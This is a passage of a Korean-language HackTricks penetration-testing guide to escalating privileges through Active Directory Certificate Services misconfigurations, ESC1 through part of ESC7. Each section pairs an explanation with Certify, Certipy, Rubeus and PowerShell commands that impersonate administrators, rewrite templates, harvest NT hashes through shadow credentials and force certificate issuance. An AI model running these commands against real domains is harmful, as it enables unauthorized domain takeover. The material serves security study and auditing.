# <span class="translation-source-anchor" id="ad-cs-domain-escalation"></span>AD CS 도메인 권한 상승

{{#include ../../../banners/hacktricks-training.md}}


**게시물의 권한 상승 기법 섹션을 요약하면 다음과 같습니다.**

- [https://specterops.io/wp-content/uploads/sites/3/2022/06/Certified_Pre-Owned.pdf](https://specterops.io/wp-content/uploads/sites/3/2022/06/Certified_Pre-Owned.pdf)<sup>[[6]](#references)</sup>
- [https://research.ifcr.dk/certipy-4-0-esc9-esc10-bloodhound-gui-new-authentication-and-request-methods-and-more-7237d88061f7](https://research.ifcr.dk/certipy-4-0-esc9-esc10-bloodhound-gui-new-authentication-and-request-methods-and-more-7237d88061f7)<sup>[[7]](#references)</sup>
- [https://github.com/ly4k/Certipy](https://github.com/ly4k/Certipy)

## <span class="translation-source-anchor" id="misconfigured-certificate-templates---esc1"></span>잘못 구성된 인증서 템플릿 - ESC1

### <span class="translation-source-anchor" id="explanation"></span>설명

### <span class="translation-source-anchor" id="misconfigured-certificate-templates---esc1-explained"></span>잘못 구성된 인증서 템플릿 - ESC1 설명

- **엔터프라이즈 CA가 권한이 낮은 사용자에게 등록 권한을 부여합니다.**
- **관리자 승인이 필요하지 않습니다.**
- **승인된 담당자의 서명이 필요하지 않습니다.**
- **인증서 템플릿의 보안 설명자가 지나치게 허용적으로 설정되어 권한이 낮은 사용자가 등록 권한을 얻을 수 있습니다.**
- **인증서 템플릿은 인증을 지원하는 EKU를 정의하도록 구성됩니다.**
  - 클라이언트 인증(OID 1.3.6.1.5.5.7.3.2), PKINIT 클라이언트 인증(1.3.6.1.5.2.3.4), 스마트 카드 로그온(OID 1.3.6.1.4.1.311.20.2.2), 모든 용도(OID 2.5.29.37.0)와 같은 확장 키 사용(EKU) 식별자 또는 EKU 없음(SubCA)이 포함됩니다.
- **템플릿에서 요청자가 인증서 서명 요청(CSR)에 subjectAltName을 포함하도록 허용합니다.**
  - Active Directory(AD)는 인증서에 subjectAltName(SAN)이 있으면 이를 우선시하여 신원을 확인합니다. 즉, CSR에 SAN을 지정하면 도메인 관리자와 같은 임의의 사용자를 사칭하는 인증서를 요청할 수 있습니다. 요청자가 SAN을 지정할 수 있는지는 인증서 템플릿의 AD 개체에서 `mspki-certificate-name-flag` 속성을 통해 확인할 수 있습니다. 이 속성은 비트마스크이며, `CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT` 플래그가 있으면 요청자가 SAN을 지정할 수 있습니다.

> [!CAUTION]
> 이러한 설정은 ESC1 템플릿 후보를 식별할 뿐, 사칭 경로가 완성되었음을 의미하지는 않습니다. 대상 주체가 해당 템플릿을 게시하는 CA에 등록할 수 있는지, CA 등록이 허용되는지, 발급된 인증서가 인증 엔드포인트의 강력한 SID 매핑 규칙을 충족하는지 확인하세요. 현재 패치된 KDC는 인증서의 SID가 대상과 일치하지 않으면 요청된 UPN을 거부할 수 있습니다. 자세한 내용은 [Microsoft의 인증서 매핑 지침](https://support.microsoft.com/en-us/servicing/os/windows-server/2022/05/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers)을 참조하세요.

**도메인 컴퓨터**에 부여된 등록 권한으로 인해 원래 사용자는 등록할 수 없더라도 준비된 컴퓨터 ID가 등록 대상이 될 수 있습니다. 컴퓨터 주체의 권한을 별도로 평가하세요. 요청하기 전에 `msPKI-Minimal-Key-Size`를 확인하세요. 템플릿에서 4096비트 RSA 키를 요구하면 클라이언트의 기본값인 2048비트 키는 거부됩니다. 요청에 제공된 대상 SID로 SID 불일치를 해결할 수 있는 것은 CA와 KDC가 결과 인증서와 매핑을 허용하는 경우뿐입니다. 템플릿 플래그나 Enroll ACE만으로는 이를 입증할 수 없습니다.

이 기능은 제품이나 배포 서비스가 HTTPS 또는 호스트 인증서를 즉시 생성하도록 지원하기 위해, 또는 이에 대한 이해 부족으로 활성화되는 경우가 있습니다.

이 옵션으로 인증서를 생성하면 경고가 발생하지만, 기존 인증서 템플릿(예: `WebServer` 템플릿을 `CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT`가 활성화된)을 복제한 다음 인증 OID를 포함하도록 수정하는 경우에는 경고가 발생하지 않는 것으로 알려져 있습니다.<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="abuse"></span>악용

**취약한 인증서 템플릿을 찾으려면** 다음을 실행하면 됩니다:

```bash
Certify.exe find /vulnerable
certipy find -username john@corp.local -password Passw0rd -dc-ip 172.16.126.128
```

**이 취약점을 악용해 관리자를 사칭하려면** 다음을 실행할 수 있습니다:

```bash
# Impersonate by setting SAN to a target principal (UPN or sAMAccountName)
Certify.exe request /ca:dc.domain.local-DC-CA /template:VulnTemplate /altname:administrator@corp.local

# Optionally pin the target's SID into the request (post-2022 SID mapping aware)
Certify.exe request /ca:dc.domain.local-DC-CA /template:VulnTemplate /altname:administrator /sid:S-1-5-21-1111111111-2222222222-3333333333-500

# Some CAs accept an otherName/URL SAN attribute carrying the SID value as well
Certify.exe request /ca:dc.domain.local-DC-CA /template:VulnTemplate /altname:administrator \
  /url:tag:microsoft.com,2022-09-14:sid:S-1-5-21-1111111111-2222222222-3333333333-500

# Certipy equivalent
certipy req -username john@corp.local -password Passw0rd! -target-ip ca.corp.local -ca 'corp-CA' \
  -template 'ESC1' -upn 'administrator@corp.local'
```

그런 다음 생성된 **인증서를 `.pfx`** 형식으로 변환하고, 다시 **Rubeus 또는 certipy를 사용해 인증**할 수 있습니다:<sup>[[5]](#references)</sup>

```bash
Rubeus.exe asktgt /user:localdomain /certificate:localadmin.pfx /password:password123! /ptt
certipy auth -pfx 'administrator.pfx' -username 'administrator' -domain 'corp.local' -dc-ip 172.16.19.100
```

Windows 바이너리 "Certreq.exe" 및 "Certutil.exe"를 사용하여 PFX를 생성할 수 있습니다: https://gist.github.com/b4cktr4ck2/95a9b908e57460d9958e8238f85ef8ee

AD 포리스트 구성 스키마에서 인증서 템플릿을 열거하려면, 특히 승인이나 서명이 필요하지 않고 클라이언트 인증 또는 스마트 카드 로그온 EKU를 갖춘 템플릿을 대상으로 `CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT` 플래그가 활성화된 템플릿을 다음 LDAP 쿼리를 실행하여 열거할 수 있습니다:

```
(&(objectclass=pkicertificatetemplate)(!(mspki-enrollmentflag:1.2.840.113556.1.4.804:=2))(|(mspki-ra-signature=0)(!(mspki-rasignature=*)))(|(pkiextendedkeyusage=1.3.6.1.4.1.311.20.2.2)(pkiextendedkeyusage=1.3.6.1.5.5.7.3.2)(pkiextendedkeyusage=1.3.6.1.5.2.3.4)(pkiextendedkeyusage=2.5.29.37.0)(!(pkiextendedkeyusage=*)))(mspkicertificate-name-flag:1.2.840.113556.1.4.804:=1))
```

## <span class="translation-source-anchor" id="misconfigured-certificate-templates---esc2"></span>잘못 구성된 인증서 템플릿 - ESC2

### <span class="translation-source-anchor" id="explanation-1"></span>설명

두 번째 악용 시나리오는 첫 번째 시나리오의 변형입니다:

1. 엔터프라이즈 CA가 권한이 낮은 사용자에게 등록 권한을 부여합니다.
2. 관리자 승인 요구 사항이 비활성화되어 있습니다.
3. 승인된 서명에 대한 요구 사항이 생략되어 있습니다.
4. 인증서 템플릿의 지나치게 허용적인 보안 설명자가 권한이 낮은 사용자에게 인증서 등록 권한을 부여합니다.
5. **인증서 템플릿에 Any Purpose EKU가 포함되어 있거나 EKU가 없도록 정의되어 있습니다.**

**Any Purpose EKU**를 사용하면 공격자는 클라이언트 인증, 서버 인증, 코드 서명 등을 포함한 **모든 목적**의 인증서를 획득할 수 있습니다. 이 시나리오를 악용하는 데 **ESC3에서 사용한 기법**을 적용할 수 있습니다.

**EKU가 없는** 인증서는 하위 CA 인증서로 작동하며, **모든 목적**으로 악용할 수 있고 **새 인증서에 서명하는 데에도 사용할 수 있습니다**. 따라서 공격자는 하위 CA 인증서를 이용해 새 인증서에 임의의 EKU나 필드를 지정할 수 있습니다.

그러나 하위 CA가 기본 설정인 **`NTAuthCertificates`** 개체에서 신뢰되지 않는 경우, **도메인 인증**용으로 생성된 새 인증서는 작동하지 않습니다. 그럼에도 공격자는 **임의의 EKU와 인증서 값을 가진 새 인증서**를 생성할 수 있습니다. 이러한 인증서는 다양한 목적(예: 코드 서명, 서버 인증 등)으로 **악용**될 가능성이 있으며, SAML, AD FS 또는 IPSec과 같은 네트워크 내 다른 애플리케이션에도 중대한 영향을 미칠 수 있습니다.<sup>[[6]](#references)</sup>

AD 포리스트 구성 스키마에서 이 시나리오에 해당하는 템플릿을 열거하려면 다음 LDAP 쿼리를 실행할 수 있습니다:

```
(&(objectclass=pkicertificatetemplate)(!(mspki-enrollmentflag:1.2.840.113556.1.4.804:=2))(|(mspki-ra-signature=0)(!(mspki-rasignature=*)))(|(pkiextendedkeyusage=2.5.29.37.0)(!(pkiextendedkeyusage=*))))
```

## <span class="translation-source-anchor" id="misconfigured-enrolment-agent-templates---esc3"></span>잘못 구성된 등록 에이전트 템플릿 - ESC3

### <span class="translation-source-anchor" id="explanation-2"></span>설명

이 시나리오는 첫 번째 및 두 번째 시나리오와 비슷하지만, **다른 EKU** (인증서 요청 에이전트)를 **악용**하고 **서로 다른 템플릿 2개** (따라서 요구 사항이 2세트 있습니다)를 사용합니다,

**인증서 요청 에이전트 EKU** (OID 1.3.6.1.4.1.311.20.2.1)는 Microsoft 문서에서 **등록 에이전트**라고 하며, 주체가 **다른 사용자를 대신해** **인증서**를 **등록**할 수 있도록 합니다.

**“등록 에이전트”** 는 이러한 **템플릿**에 등록한 다음, 그 결과로 얻은 **인증서를 사용해 다른 사용자를 대신하여 CSR에 공동 서명합니다**. 그런 다음 CA에 **공동 서명된 CSR**을 **전송**하고, **“대신 등록”을 허용하는** **템플릿**에 등록합니다. 그러면 CA는 **“다른” 사용자의 인증서**를 발급합니다.<sup>[[6]](#references)</sup>

**요구 사항 1:**

- 엔터프라이즈 CA가 권한이 낮은 사용자에게 등록 권한을 부여합니다.
- 관리자 승인 요구 사항이 생략되어 있습니다.
- 승인된 서명이 필요하지 않습니다.
- 인증서 템플릿의 보안 설명자가 지나치게 허용적이어서 권한이 낮은 사용자에게 등록 권한을 부여합니다.
- 인증서 템플릿에 인증서 요청 에이전트 EKU가 포함되어 있어 다른 주체를 대신해 다른 인증서 템플릿을 요청할 수 있습니다.

**요구 사항 2:**

- 엔터프라이즈 CA가 권한이 낮은 사용자에게 등록 권한을 부여합니다.
- 관리자 승인을 우회합니다.
- 버전 1 대상 템플릿은 최신 세분화된 발급 정책 제어 없이도 등록 에이전트를 허용할 수 있습니다. 버전 2 이상에서는 버전만을 이유로 템플릿을 제외하지 말고 애플리케이션 정책 발급 요구 사항과 승인된 서명을 평가해야 합니다.
- 인증서 템플릿에 정의된 EKU가 도메인 인증을 허용합니다.
- CA에 등록 에이전트 제한이 적용되지 않습니다.

대상 템플릿은 선택한 CA에서 게시되어 있어야 하고, 대상 계정에 등록을 허용하며, 의도한 도메인 인증 용도를 지원해야 합니다. 해당 계정에 필요한 주체/SAN 속성이 있는지 확인하세요. 예를 들어, AD의 이메일 주소로 주체를 생성하는 템플릿은 필요한 `mail` 값이 없는 계정에 인증서를 발급할 수 없습니다. 에이전트 인증서만으로는 이러한 대상 템플릿 조건을 충족하지 않습니다.

### <span class="translation-source-anchor" id="abuse-1"></span>악용

[**Certify**](https://github.com/GhostPack/Certify) 또는 [**Certipy**](https://github.com/ly4k/Certipy)를 사용하여 이 시나리오를 악용할 수 있습니다.<sup>[[4]](#references)</sup>

```bash
# Request an enrollment agent certificate
Certify.exe request /ca:DC01.DOMAIN.LOCAL\DOMAIN-CA /template:Vuln-EnrollmentAgent
certipy req -username john@corp.local -password Passw0rd! -target-ip ca.corp.local' -ca 'corp-CA' -template 'templateName'

# Enrollment agent certificate to issue a certificate request on behalf of
# another user to a template that allow for domain authentication
Certify.exe request /ca:DC01.DOMAIN.LOCAL\DOMAIN-CA /template:User /onbehalfof:CORP\itadmin /enrollment:enrollmentcert.pfx /enrollcertpwd:asdf
certipy req -username john@corp.local -password Pass0rd! -target-ip ca.corp.local -ca 'corp-CA' -template 'User' -on-behalf-of 'corp\administrator' -pfx 'john.pfx'

# Use Rubeus with the certificate to authenticate as the other user
Rubeu.exe asktgt /user:CORP\itadmin /certificate:itadminenrollment.pfx /password:asdf
```

엔터프라이즈 CA는 **등록 에이전트 인증서**를 **취득**할 수 있는 **사용자** , 등록 **에이전트**가 등록할 수 있는 템플릿, 그리고 등록 에이전트가 대신 작업할 수 있는 **계정**을 제한할 수 있습니다. `certsrc.msc` **스냅인**을 열고, **CA를 마우스 오른쪽 버튼으로 클릭한 다음**, **속성을 클릭하고**, **이동**하여 “Enrollment Agents” 탭을 여는 방식으로 설정합니다.

하지만 CA의 **기본** 설정은 “**등록 에이전트를 제한하지 않음**”입니다. 관리자가 등록 에이전트 제한을 활성화하고 “등록 에이전트 제한”으로 설정하더라도 기본 구성은 여전히 매우 관대합니다. 이를 통해 **Everyone**이 누구로든 모든 템플릿에 등록할 수 있습니다.

### <span class="translation-source-anchor" id="windows-only-powershell-pocs-with-certi-bhai"></span>Certi-Bhai를 이용한 Windows 전용 PowerShell PoC

[**Certi-Bhai**](https://github.com/incredibleindishell/Certi-Bhai)는 Certify나 Certipy 없이 ESC1 및 ESC2/ESC3을 실습합니다. 스크립트는 `X509Enrollment` COM API를 사용해 내보낼 수 있는 2048비트 RSA 키를 만들고, PKCS#10 요청을 구성한 뒤, LDAP를 통해 첫 번째 `pKIEnrollmentService`를 찾고, `CertificateAuthority.Request`를 통해 제출한 다음, 응답을 `Cert:\CurrentUser\My`에 설치하고 Base64로 인코딩된 PFX를 내보냅니다. ESC1 스크립트는 공격자가 선택한 UPN SAN(`XCN_CERT_ALT_NAME_USER_PRINCIPLE_NAME`, 값 `0xb`)을 추가하는 반면, ESC2/ESC3 스크립트는 첫 번째 인증서를 사용해 온비핼프오브 요청에 서명합니다.<sup>[[27]](#references)</sup>

```powershell
# ESC1: supply the identity in the subject and UPN SAN
.\ESC1\esc1.ps1 -subjectName "CN=Administrator,CN=Users,DC=corp,DC=local" `
  -altName "administrator@corp.local" -templateName "VulnESC1" -pfxPass "PfxPass!"

# ESC2/ESC3: obtain an agent-capable certificate, then enroll for the target
.\ESC3\esc3_working.ps1 -templateName "VulnEnrollmentAgent" `
  -target_user "administrator" -domain "CORP" -pfxPass "PfxPass!"
```

스크립트는 Rubeus에서 바로 사용할 수 있도록 개인 키가 포함된 **PFX**의 Base64를 출력합니다. 이를 `[Convert]::ToBase64String($cert.RawData)`로 대체하지 마세요. `RawData`는 공개 인증서만 인코딩하므로 PKINIT 요청에 서명할 수 없습니다.<sup>[[5]](#references)[[27]](#references)</sup>

```powershell
Rubeus.exe asktgt /user:administrator /certificate:<BASE64_PFX> /password:PfxPass! /nowrap
```

## <span class="translation-source-anchor" id="vulnerable-certificate-template-access-control---esc4"></span>취약한 인증서 템플릿 접근 제어 - ESC4

### <span class="translation-source-anchor" id="explanation-3"></span>**설명**

**인증서 템플릿**의 **보안 설명자**는 특정 **AD 보안 주체**가 템플릿과 관련해 보유한 **권한**을 정의합니다.

**공격자**가 **템플릿**을 **변경**하고 **악용 가능한 잘못된 구성**을 **설정**하는 데 필요한 **권한**을 보유하고, **이전 섹션**에서 설명한 권한 상승을 유도할 수 있습니다.

인증서 템플릿에 적용되는 주요 권한은 다음과 같습니다.<sup>[[6]](#references)</sup>

- **Owner(소유자):** 개체에 대한 암묵적 제어 권한을 부여하여 모든 특성을 수정할 수 있게 합니다.
- **FullControl(전체 제어):** 모든 특성을 변경할 수 있는 기능을 포함해 개체에 대한 완전한 권한을 부여합니다.
- **WriteOwner(소유자 쓰기):** 개체의 소유자를 공격자가 제어하는 보안 주체로 변경할 수 있습니다.
- **WriteDacl(DACL 쓰기):** 액세스 제어를 조정하여 공격자에게 FullControl 권한을 부여할 수 있습니다.
- **WriteProperty(속성 쓰기):** 개체의 모든 속성을 편집할 수 있습니다.

또한 `CN=Certificate Templates,CN=Public Key Services,CN=Services,...` 컨테이너의 DACL도 검토하세요. 적용 가능한 `CreateChild` ACE가 [`pKICertificateTemplate` 클래스](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adsc/db4b45f7-e57a-4ae1-9b8f-1b107b69d98c)로 범위가 지정되어 있거나 광범위한 전체 제어 권한이 있는 경우, 이는 새 템플릿 개체를 만들 수 있는 후보입니다. [Microsoft 문서](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-wcce/9279abb2-3dfa-4631-845c-43c187ac4b44)에 따르면 컨테이너에 이러한 템플릿 개체가 저장됩니다. 생성이 실제로 가능한지 판단하기 전에 일치하는 거부 ACE와 상속 설정을 검토하세요. 템플릿을 만들었다고 해서 인증서가 자동으로 발급되는 것은 아닙니다. CA가 템플릿을 게시해야 하고, 요청 주체에게 등록 권한이 있어야 하며, 인증 엔드포인트에서 인증서가 의도한 ID에 매핑되어야 합니다.

### <span class="translation-source-anchor" id="abuse-2"></span>악용

템플릿 및 기타 PKI 객체에 대한 편집 권한이 있는 주체를 식별하려면 Certify로 열거합니다.

```bash
Certify.exe find /showAllPermissions
Certify.exe pkiobjects /domain:corp.local /showAdmins
```

앞선 예와 유사한 권한 상승의 예입니다.

<figure><img src="../../../images/image (814).png" alt=""><figcaption></figcaption></figure>

ESC4는 사용자가 인증서 템플릿에 대한 쓰기 권한을 가진 경우를 말합니다. 예를 들어 인증서 템플릿의 구성을 덮어써서 템플릿이 ESC1에 취약하도록 악용할 수 있습니다.

등록자가 주체를 지정할 수 있도록 이미 허용하지만 서버 인증 용도만 있는 템플릿은 그 자체로 사용자 로그온용 템플릿이 아닙니다. 유효한 템플릿 제어 권한이 있으면 공격자는 인증서를 요청하기 전에 인증 관련 EKU 또는 애플리케이션 정책을 변경할 수 있습니다. [Microsoft는 스마트 카드 로그온 EKU의 로그인 용도를 문서화하고 있습니다](https://learn.microsoft.com/en-us/windows-server/identity/ad-cs/certificate-template-concepts). CA가 수정된 템플릿을 게시하고, 요청자에게 등록 권한이 있으며, 승인 및 서명 요건이 충족되고, 발급된 인증서가 의도한 계정에 매핑되는지 확인합니다. 특히 [전체 적용 모드의 패치된 도메인 컨트롤러](https://support.microsoft.com/en-us/servicing/os/windows-server/2022/05/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers)는 강력한 매핑이 없는 인증서를 거부합니다. 요청에 대상 UPN을 추가해도 이 요건을 우회할 수 없습니다.

위 경로에서 볼 수 있듯이 이러한 권한을 가진 것은 `JOHNPC`뿐이지만, 사용자 `JOHN`에게는 `JOHNPC`로 연결되는 새로운 `AddKeyCredentialLink` 엣지가 있습니다. 이 기법은 인증서와 관련되어 있으므로, 이 공격도 구현했습니다. 이를 [섀도 자격 증명](https://posts.specterops.io/shadow-credentials-abusing-key-trust-account-mapping-for-takeover-8ee1a53566ab)이라고 합니다.<sup>[[8]](#references)</sup> 피해자의 NT 해시를 가져오는 Certipy의 `shadow auto` 명령을 간단히 살펴보겠습니다.

```bash
certipy shadow auto 'corp.local/john:Passw0rd!@dc.corp.local' -account 'johnpc'
```

**Certipy**는 단일 명령으로 인증서 템플릿 구성을 덮어쓸 수 있습니다. **기본적으로** Certipy는 구성을 **덮어써서** **ESC1에 취약하게** 만듭니다. 이전 구성을 저장하려면 **`-save-old` 매개변수를 지정할 수도 있습니다**. 이는 공격 후 구성을 **복원**할 때 유용합니다.

```bash
# Make template vuln to ESC1
certipy template -username john@corp.local -password Passw0rd -template ESC4-Test -save-old

# Exploit ESC1
certipy req -username john@corp.local -password Passw0rd -ca corp-DC-CA -target ca.corp.local -template ESC4-Test -upn administrator@corp.local

# Restore config
certipy template -username john@corp.local -password Passw0rd -template ESC4-Test -configuration ESC4-Test.json
```

## <span class="translation-source-anchor" id="vulnerable-pki-object-access-control---esc5"></span>취약한 PKI 객체 액세스 제어 - ESC5

### <span class="translation-source-anchor" id="explanation-4"></span>설명

인증서 템플릿과 인증 기관 외에도 여러 객체를 포함하는, ACL 기반 관계의 광범위한 상호 연결망은 전체 AD CS 시스템의 보안에 영향을 미칠 수 있습니다. 보안에 중대한 영향을 줄 수 있는 객체는 다음과 같습니다.

- S4U2Self 또는 S4U2Proxy와 같은 메커니즘을 통해 손상될 수 있는 CA 서버의 AD 컴퓨터 객체.
- CA 서버의 RPC/DCOM 서버.
- 특정 컨테이너 경로 `CN=Public Key Services,CN=Services,CN=Configuration,DC=<DOMAIN>,DC=<COM>` 내의 모든 하위 AD 객체 또는 컨테이너. 이 경로에는 인증서 템플릿 컨테이너, 인증 기관 컨테이너, NTAuthCertificates 객체, 등록 서비스 컨테이너 등의 컨테이너와 객체가 포함되며, 이에 국한되지 않습니다.

낮은 권한을 가진 공격자가 이러한 핵심 구성 요소 중 하나라도 장악하면 PKI 시스템의 보안이 침해될 수 있습니다.<sup>[[6]](#references)</sup>

## EDITF_ATTRIBUTESUBJECTALTNAME2 - ESC6

### <span class="translation-source-anchor" id="explanation-5"></span>설명

[**CQure Academy 게시물**](https://cqureacademy.com/blog/enhanced-key-usage)에서 다루는 주제는 Microsoft가 설명한 **`EDITF_ATTRIBUTESUBJECTALTNAME2`** 플래그의 영향도 다룹니다. 인증 기관(CA)에서 이 구성을 활성화하면 Active Directory®에서 생성된 요청을 포함해 **모든 요청**의 **주체 대체 이름**에 **사용자 정의 값**을 포함할 수 있습니다. 따라서 이 설정을 통해 **침입자**는 도메인 **인증**용으로 구성된 **모든 템플릿**을 사용해 인증서를 등록할 수 있습니다. 특히 표준 사용자 템플릿처럼 권한이 **낮은** 사용자도 등록할 수 있는 템플릿이 이에 해당합니다. 그 결과 침입자는 인증서를 획득해 도메인 관리자나 도메인 내 **다른 활성 주체 누구로든** 인증할 수 있습니다.<sup>[[9]](#references)</sup>

**참고**: `certreq.exe`에서 `-attrib "SAN:"` 인수를 사용해 인증서 서명 요청(CSR)에 **대체 이름**을 추가하는 방식(“이름-값 쌍”이라고 함)은 ESC1에서 SAN을 악용하는 전략과 **차이가 있습니다** . 여기서 차이는 **계정 정보가 캡슐화되는 방식**에 있습니다. 확장 항목이 아니라 인증서 특성에 포함됩니다.

### <span class="translation-source-anchor" id="abuse-3"></span>악용

설정의 활성화 여부를 확인하려면 다음 명령과 `certutil.exe`를 사용할 수 있습니다:

```bash
certutil -config "CA_HOST\CA_NAME" -getreg "policy\EditFlags"
```

이 작업은 기본적으로 **원격 레지스트리 액세스**를 사용하므로, 다음과 같은 대체 방법을 사용할 수도 있습니다:

```bash
reg.exe query \\<CA_SERVER>\HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Services\CertSvc\Configuration\<CA_NAME>\PolicyModules\CertificateAuthority_MicrosoftDefault.Policy\ /v EditFlags
```

[**Certify**](https://github.com/GhostPack/Certify) 및 [**Certipy**](https://github.com/ly4k/Certipy)와 같은 도구는 이 잘못된 구성을 탐지하고 악용할 수 있습니다:<sup>[[4]](#references)</sup>

```bash
# Detect vulnerabilities, including this one
Certify.exe find

# Exploit vulnerability
Certify.exe request /ca:dc.domain.local\theshire-DC-CA /template:User /altname:localadmin
certipy req -username john@corp.local -password Passw0rd -ca corp-DC-CA -target ca.corp.local -template User -upn administrator@corp.local
```

이 설정을 변경하려면 **도메인 관리** 권한 또는 이에 상응하는 권한을 보유하고 있다는 전제하에, 다음 명령을 임의의 워크스테이션에서 실행할 수 있습니다:

```bash
certutil -config "CA_HOST\CA_NAME" -setreg policy\EditFlags +EDITF_ATTRIBUTESUBJECTALTNAME2
```

환경에서 이 구성을 비활성화하려면 다음 명령으로 플래그를 제거할 수 있습니다:

```bash
certutil -config "CA_HOST\CA_NAME" -setreg policy\EditFlags -EDITF_ATTRIBUTESUBJECTALTNAME2
```

> [!WARNING]
> 2022년 5월 보안 업데이트 이후 새로 발급되는 **인증서**에는 **요청자의 `objectSid` 속성**을 포함하는 **보안 확장**이 들어갑니다. ESC1의 경우 이 SID는 지정된 SAN에서 파생됩니다. 그러나 **ESC6**의 경우 SID는 SAN이 아니라 **요청자의 `objectSid`** 를 반영합니다.\
> ESC6을 악용하려면 시스템이 ESC10(취약한 인증서 매핑)에 취약해야 하며, 이 경우 **새 보안 확장보다 SAN을 우선시합니다**.

## <span class="translation-source-anchor" id="vulnerable-certificate-authority-access-control---esc7"></span>취약한 인증 기관 액세스 제어 - ESC7

### <span class="translation-source-anchor" id="attack-1"></span>공격 1

#### <span class="translation-source-anchor" id="explanation-6"></span>설명

인증 기관의 액세스 제어는 CA 작업을 관리하는 일련의 권한을 통해 유지됩니다. 이 권한은 `certsrv.msc`에 액세스해 CA를 마우스 오른쪽 버튼으로 클릭하고 속성을 선택한 다음 보안 탭으로 이동하면 확인할 수 있습니다. 또한 다음과 같은 명령을 사용해 PSPKI 모듈로 권한을 열거할 수 있습니다:

```bash
Get-CertificationAuthority -ComputerName dc.domain.local | Get-CertificationAuthorityAcl | select -expand Access
```

이를 통해 각각 “CA 관리자” 및 “인증서 관리자” 역할에 해당하는 기본 권한, 즉 **`ManageCA`** 와 **`ManageCertificates`** 에 대한 통찰을 얻을 수 있습니다.<sup>[[6]](#references)</sup>

#### <span class="translation-source-anchor" id="abuse-4"></span>악용

인증 기관에 대한 **`ManageCA`** 권한이 있으면 주체가 PSPKI를 사용해 원격으로 설정을 조작할 수 있습니다. 여기에는 모든 템플릿에서 SAN 지정을 허용하도록 **`EDITF_ATTRIBUTESUBJECTALTNAME2`** 플래그를 전환하는 작업이 포함되며, 이는 도메인 권한 상승의 중요한 요소입니다.

PSPKI의 **Enable-PolicyModuleFlag** cmdlet을 사용하면 이 과정을 간소화하여 GUI에서 직접 조작하지 않고도 변경할 수 있습니다.

**`ManageCertificates`** 권한이 있으면 보류 중인 요청을 승인하여 "CA 인증서 관리자 승인" 보호 기능을 사실상 우회할 수 있습니다.

**Certify**와 **PSPKI** 모듈을 함께 사용하여 인증서를 요청하고, 승인하고, 다운로드할 수 있습니다:

```bash
# Request a certificate that will require an approval
Certify.exe request /ca:dc.domain.local\theshire-DC-CA /template:ApprovalNeeded
[...]
[*] CA Response      : The certificate is still pending.
[*] Request ID       : 336
[...]

# Use PSPKI module to approve the request
Import-Module PSPKI
Get-CertificationAuthority -ComputerName dc.domain.local | Get-PendingRequest -RequestID 336 | Approve-CertificateRequest

# Download the certificate
Certify.exe download /ca:dc.domain.local\theshire-DC-CA /id:336
```

### <span class="translation-source-anchor" id="attack-2"></span>공격 2

#### <span class="translation-source-anchor" id="explanation-7"></span>설명

> [!WARNING]
> **이전 공격**에서는 **`Manage CA`** 권한을 사용해 **활성화**된 **EDITF_ATTRIBUTESUBJECTALTNAME2** 플래그로 **ESC6 공격**을 수행했지만, CA 서비스(`CertSvc`)를 다시 시작하기 전까지는 아무런 효과가 없습니다. 사용자에게 `Manage CA` 액세스 권한이 있으면 **서비스를 다시 시작할 수도** 있습니다. 하지만 **그렇다고 사용자가 원격으로 서비스를 다시 시작할 수 있다는 의미는 아닙니다**. 또한 2022년 5월 보안 업데이트가 적용된 대부분의 환경에서는 E**SC6가 기본 상태에서 작동하지 않을 수 있습니다** .

따라서 여기서는 다른 공격을 소개합니다.

Perquisites:

- **`ManageCA` 권한만**
- **`Manage Certificates`** 권한(**`ManageCA`** 에서 부여 가능)
- 인증서 템플릿 **`SubCA`** 가 **활성화되어 있어야 합니다** (**`ManageCA`** 에서 활성화 가능).

이 기법은 `Manage CA` _및_ `Manage Certificates` 액세스 권한이 있는 사용자가 **실패한 인증서 요청도 발급할 수 있다**는 사실에 기반합니다. **`SubCA`** 인증서 템플릿은 **ESC1에 취약하지만** 템플릿에 등록할 수 있는 사용자는 **관리자뿐입니다** . 따라서 **사용자**는 **요청**하여 **`SubCA`** 에 등록할 수 있지만, 이는 **거부**되지만 **이후 관리자가 해당 요청을 발급할 수 있습니다**.<sup>[[6]](#references)</sup>

#### <span class="translation-source-anchor" id="abuse-5"></span>악용

새 담당자로 사용자 계정을 추가하면 **`Manage Certificates`** 액세스 권한을 자신에게 부여할 수 있습니다.

```bash
certipy ca -ca 'corp-DC-CA' -add-officer john -username john@corp.local -password Passw0rd
Certipy v4.0.0 - by Oliver Lyak (ly4k)

[*] Successfully added officer 'John' on 'corp-DC-CA'
```

`-enable-template` 매개변수를 사용하면 CA에서 **`SubCA`** 템플릿을 **활성화할 수 있습니다** . 기본적으로 `SubCA` 템플릿은 활성화되어 있습니다.

```bash
# List templates
certipy ca -username john@corp.local -password Passw0rd! -target-ip ca.corp.local -ca 'corp-CA' -enable-template 'SubCA'
## If SubCA is not there, you need to enable it

# Enable SubCA
certipy ca -ca 'corp-DC-CA' -enable-template SubCA -username john@corp.local -password Passw0rd
Certipy v4.0.0 - by Oliver Lyak (ly4k)

[*] Successfully enabled 'SubCA' on 'corp-DC-CA'
```

이 공격에 필요한 전제 조건을 충족했다면, 먼저 **`SubCA` 템플릿을 기반으로 인증서를 요청**할 수 있습니다.

**이 요청은 거부되지만**, 개인 키를 저장하고 요청 ID를 기록해 둡니다.

```bash
certipy req -username john@corp.local -password Passw0rd -ca corp-DC-CA -target ca.corp.local -template SubCA -upn administrator@corp.local
Certipy v4.0.0 - by Oliver Lyak (ly4k)

[*] Requesting certificate via RPC
[-] Got error while trying to request certificate: code: 0x80094012 - CERTSRV_E_TEMPLATE_DENIED - The permissions on the certificate template do not allow the current user to enroll for this type of certificate.
[*] Request ID is 785
Would you like to save the private key? (y/N) y
[*] Saved private key to 785.key
[-] Failed to request certificate
```

**`Manage CA` 및 `Manage Certificates`** 권한이 있으므로, `ca` 명령과 `-issue-request <request ID>` 매개변수를 사용해 **실패한 인증서 요청을 발급**할 수 있습니다.

```bash
certipy ca -ca 'corp-DC-CA' -issue-request 785 -username john@corp.local -password Passw0rd
